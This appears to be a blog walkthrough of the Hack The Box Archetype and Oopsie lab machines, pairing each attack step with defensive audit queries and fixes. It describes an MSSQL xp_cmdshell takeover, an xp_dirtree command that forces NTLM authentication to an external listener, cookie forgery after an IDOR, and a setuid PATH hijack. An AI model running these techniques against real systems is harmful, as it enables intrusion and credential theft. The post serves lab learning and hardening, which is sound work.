---
title: "Hack The Box Tier 2 — Archetype & Oopsie (Service & IDOR Auditing)"
description: "HTB Starting Point Tier 2 walkthrough notes for Archetype and Oopsie: auditing backup configs, least-privilege MSSQL accounts, IDOR cookie checks, and relative PATH hygiene."
pubDate: "2025-02-19"
slug: "htb-tier2-archetype-and-oopsie"
category: "Web"
series: "hackthebox"
seriesOrder: 3
difficulty: "Intermediate"
tags: ["hackthebox", "web", "cookies-sessions", "auth-bypass", "priv-esc", "idor"]
officialUrl: "https://app.hackthebox.com/starting-point"
comments: true
readingTime: 6
---

Real incident postmortems rarely hinge on a single exotic zero-day; they happen when three or four routine trust boundaries erode at once. **Archetype** and **Oopsie** mark that exact jump in Hack The Box Starting Point Tier 2—bridging exposed SMB build artifacts, over-privileged MSSQL service roles, client-trusted authorization cookies, and setuid helpers executing unqualified shell commands.

![Suisei Sparkle](/assets/images/picoctf/suisei-1.gif)

## Mapping the Cross-Layer Trust Boundaries

Looking at both targets as connected systems rather than isolated puzzles makes every escalation step predictable:

```text
[Archetype] SMB 'backups' (anon) ──> prod.dtsConfig ──> MSSQL sysadmin + xp_cmdshell ──> OS Shell
[Oopsie]    IDOR (?id=1) ──────────> Forge Cookie (role=admin) ──> Upload / Shell ──> SUID PATH Hijack
```

In both chains, breaking *any* individual link stops the takeover, yet proper architecture auditing fixes the root design assumption at each tier.

## Archetype: Unscrubbed SSIS Artifacts & SQL Server Privilege

Enumerating SMB shares on Archetype exposes a guest-readable `backups` share containing an SSIS deployment configuration (`prod.dtsConfig`). By default, SSIS package protection levels (`EncryptSensitiveWithUserKey`) strip or DPAPI-encrypt connection passwords when exported—unless an engineer sets `DontSaveSensitive` alongside an unencrypted `.dtsConfig` XML override during deployment:

```xml
<DTSConfiguration>
  <Configuration ConfiguredType="Property" Path="\Package.Connections[Destination].Properties[ConnectionString]" ValueType="String">
    <ConfiguredValue>Data Source=.;User ID=ARCHETYPE\sql_svc;Password=REDACTED_LAB_SECRET;Initial Catalog=Catalog;Provider=SQLNCLI10.1;</ConfiguredValue>
  </Configuration>
</DTSConfiguration>
```

On a hardened host, an ETL service credential only queries the `Catalog` database. On Archetype, `ARCHETYPE\sql_svc` is a member of the `sysadmin` fixed server role and `xp_cmdshell` is enabled—turning any TDS (`1433/tcp`) login into direct OS command execution under the SQL Server service account. Notice also how SQL Server exposes outbound coercion vectors even when `xp_cmdshell` is disabled: calling `EXEC master..xp_dirtree '\\10.10.14.x\share';` forces the SQL Server service account to authenticate over SMB to an external listener, leaking Net-NTLMv2 challenge/response hashes for offline cracking or cross-protocol relay if outbound `445/tcp` is permitted.

Another subtle edge case in MSSQL hardening is `xp_cmdshell_proxy_account`. When non-`sysadmin` users are ever delegated `xp_cmdshell` execution, SQL Server impersonates that proxy credential rather than the service account itself; for `sysadmin` members, however, `xp_cmdshell` always runs directly under the SQL Server process token—meaning any `SeImpersonatePrivilege` held by a standard Windows service account immediately escalates to `NT AUTHORITY\SYSTEM`. On the detection side, every `xp_cmdshell` invocation produces a clear parent-child process anomaly in Windows Event ID `4688` (or Sysmon Event ID `1`): `sqlservr.exe` spawning `cmd.exe` alongside a network logon (`Event ID 4624`, Logon Type `3`) over `1433/tcp`, which almost never happens in healthy database workloads.

Audit SQL Server instances directly for dangerous extended procedures and over-broad `sysadmin` membership:

```sql
-- Check xp_cmdshell, Ole Automation, and CLR state
SELECT name, value_in_use
FROM sys.configurations
WHERE name IN ('show advanced options', 'xp_cmdshell', 'Ole Automation Procedures', 'clr enabled');

-- List all principals holding sysadmin rights
SELECT m.name AS login_name, m.type_desc, r.name AS server_role
FROM sys.server_role_members srm
JOIN sys.server_principals r ON srm.role_principal_id = r.principal_id
JOIN sys.server_principals m ON srm.member_principal_id = m.principal_id
WHERE r.name = 'sysadmin';

-- Remediation: disable xp_cmdshell and revoke unnecessary sysadmin roles
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 0; RECONFIGURE;
```

At the Windows layer, run SQL Server under a **Group Managed Service Account (gMSA)** without local administrator or `SeImpersonatePrivilege` abuse paths unless explicitly needed, restrict SMB share ACLs away from `Everyone`/`Guest`, and strip `.dtsConfig` secrets into Windows Credential Manager or a vault injected at runtime.

## Oopsie: IDOR Enumeration & Client-Trusted Cookies

Oopsie shifts to a PHP web tier where `/cdn-cgi/login/admin.php` exposes account records and file uploads. Inspecting the HTTP exchange reveals two distinct authorization defects stacked on the same endpoint:

```http
GET /cdn-cgi/login/admin.php?content=accounts&id=1 HTTP/1.1
Host: oopsie.htb.local
Cookie: user=34322; role=guest

HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

<tr><td>1</td><td>admin</td><td>admin@megacorp.htb</td></tr>
```

First, the query handler suffers from **Broken Object-Level Authorization (IDOR)**: supplying `id=1` returns the administrator's numeric `user` identifier (`34322`) and email without verifying whether the current session owns `id=1`. Second, the upload controller checks authorization by trusting raw client-supplied `user` and `role` cookies directly instead of binding authorization state to a cryptographic server session.

Changing the cookie header to `role=admin; user=34322` immediately unlocks privileged upload functionality. Notice two subtle lessons that appear constantly in real web code reviews. First, even if `user` used a random UUID instead of `34322`, trusting an unsigned `role=admin` cookie would still allow vertical privilege escalation unless the entire authorization context is verified server-side or HMAC-authenticated. Second, legacy PHP controllers often issue `header('Location: /login.php');` on failed auth without calling `exit;` immediately afterward—allowing curl or intercepting proxies to read the full privileged HTML body inside the `302` response payload!

```php
<?php
session_start();

// Enforce authentication and role check from server-side session storage
if (empty($_SESSION['user_id']) || ($_SESSION['role'] ?? '') !== 'admin') {
    http_response_code(403);
    exit('Forbidden: administrative session required.');
}

// Enforce object ownership when reading non-admin account endpoints
$requestedId = filter_input(INPUT_GET, 'id', FILTER_VALIDATE_INT);
if (!$requestedId || ($requestedId !== (int) $_SESSION['user_id'] && $_SESSION['role'] !== 'admin')) {
    http_response_code(403);
    exit('Forbidden: unauthorized account reference.');
}
```

If stateless cookies are unavoidable in a distributed service, store `user_id` and `role` inside an HMAC-SHA256 or AEAD-sealed token and verify the signature in constant time with `hash_equals()` before parsing any claim.

## ELF Setuid Helpers & Relative `PATH` Hijacking

After landing on Oopsie as `www-data`, local enumeration finds a setuid-root binary (`bugtracker`) that invokes `cat` without an absolute path. This highlights an important distinction in Linux privilege boundaries:

- When executing a setuid ELF (`euid=0, ruid=33`, mode `04755` shown as `-rwsr-xr-x`), the kernel sets the `AT_SECURE` auxiliary vector flag, causing `ld-linux.so` to ignore dangerous dynamic-linker variables such as `LD_PRELOAD` and `LD_LIBRARY_PATH`.
- **However**, `AT_SECURE` does **not** sanitize `PATH`. When C code calls `system("cat /root/reports/...")` or `popen(...)`, libc forks `/bin/sh -c`, and the shell resolves `cat` by walking the caller's `PATH` left-to-right. Placing a writable directory ahead of `/usr/bin` lets an unprivileged user substitute their own executable while retaining `euid=0`. On older or non-standard `/bin/sh` setups, shell metacharacters inside arguments passed to `system()` compound the issue further.

Verify setuid binaries and unsafe shell invocations during image audits with:

```bash
# Locate SUID/SGID executables and inspect for shell-spawning symbols
find / -xdev \( -perm -4000 -o -perm -2000 \) -type f 2>/dev/null
nm -u /usr/bin/bugtracker 2>/dev/null | grep -E 'system|popen|exec'
strings /usr/bin/bugtracker | grep -E '^/bin/|cat '
```

To fix this cleanly in native code, eliminate `/bin/sh` entirely: call `execve("/bin/cat", argv, clean_env)`—or better yet, read the target file directly with `open()`/`read()` after validating path canonicalization (`realpath`) and user permissions—and replace broad setuid bits with scoped `sudo` entries or minimal Linux capabilities (`cap_dac_read_search` only where strictly justified). Never rely on `setenv("PATH", ...)` alone inside a binary that still invokes `system()`, because shell argument injection remains a hazard if any parameter reaches `/bin/sh -c`.

## Defensive Verification Across Both Tiers

- **File Shares & Repos:** Run automated secret checks (such as `gitleaks` or `trufflehog`) across CI artifacts and internal SMB shares for `.dtsConfig`, `.env`, and `.bak` files; disable SMB guest access via Group Policy.
- **SQL Server:** Enforce `xp_cmdshell = 0`, remove application logins from `sysadmin`, and block outbound `445/tcp` from database subnets to prevent `xp_dirtree` NTLM relay leaks.
- **Web Controllers:** Store session roles strictly server-side (or inside HMAC-verified tokens using `hash_equals()`), and enforce object-level ownership tests in automated integration suites.
- **Linux Hosts:** Audit SUID binaries on every golden image build and strip any binary relying on `system()` or relative `PATH` lookups.

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/automation/sui.gif)
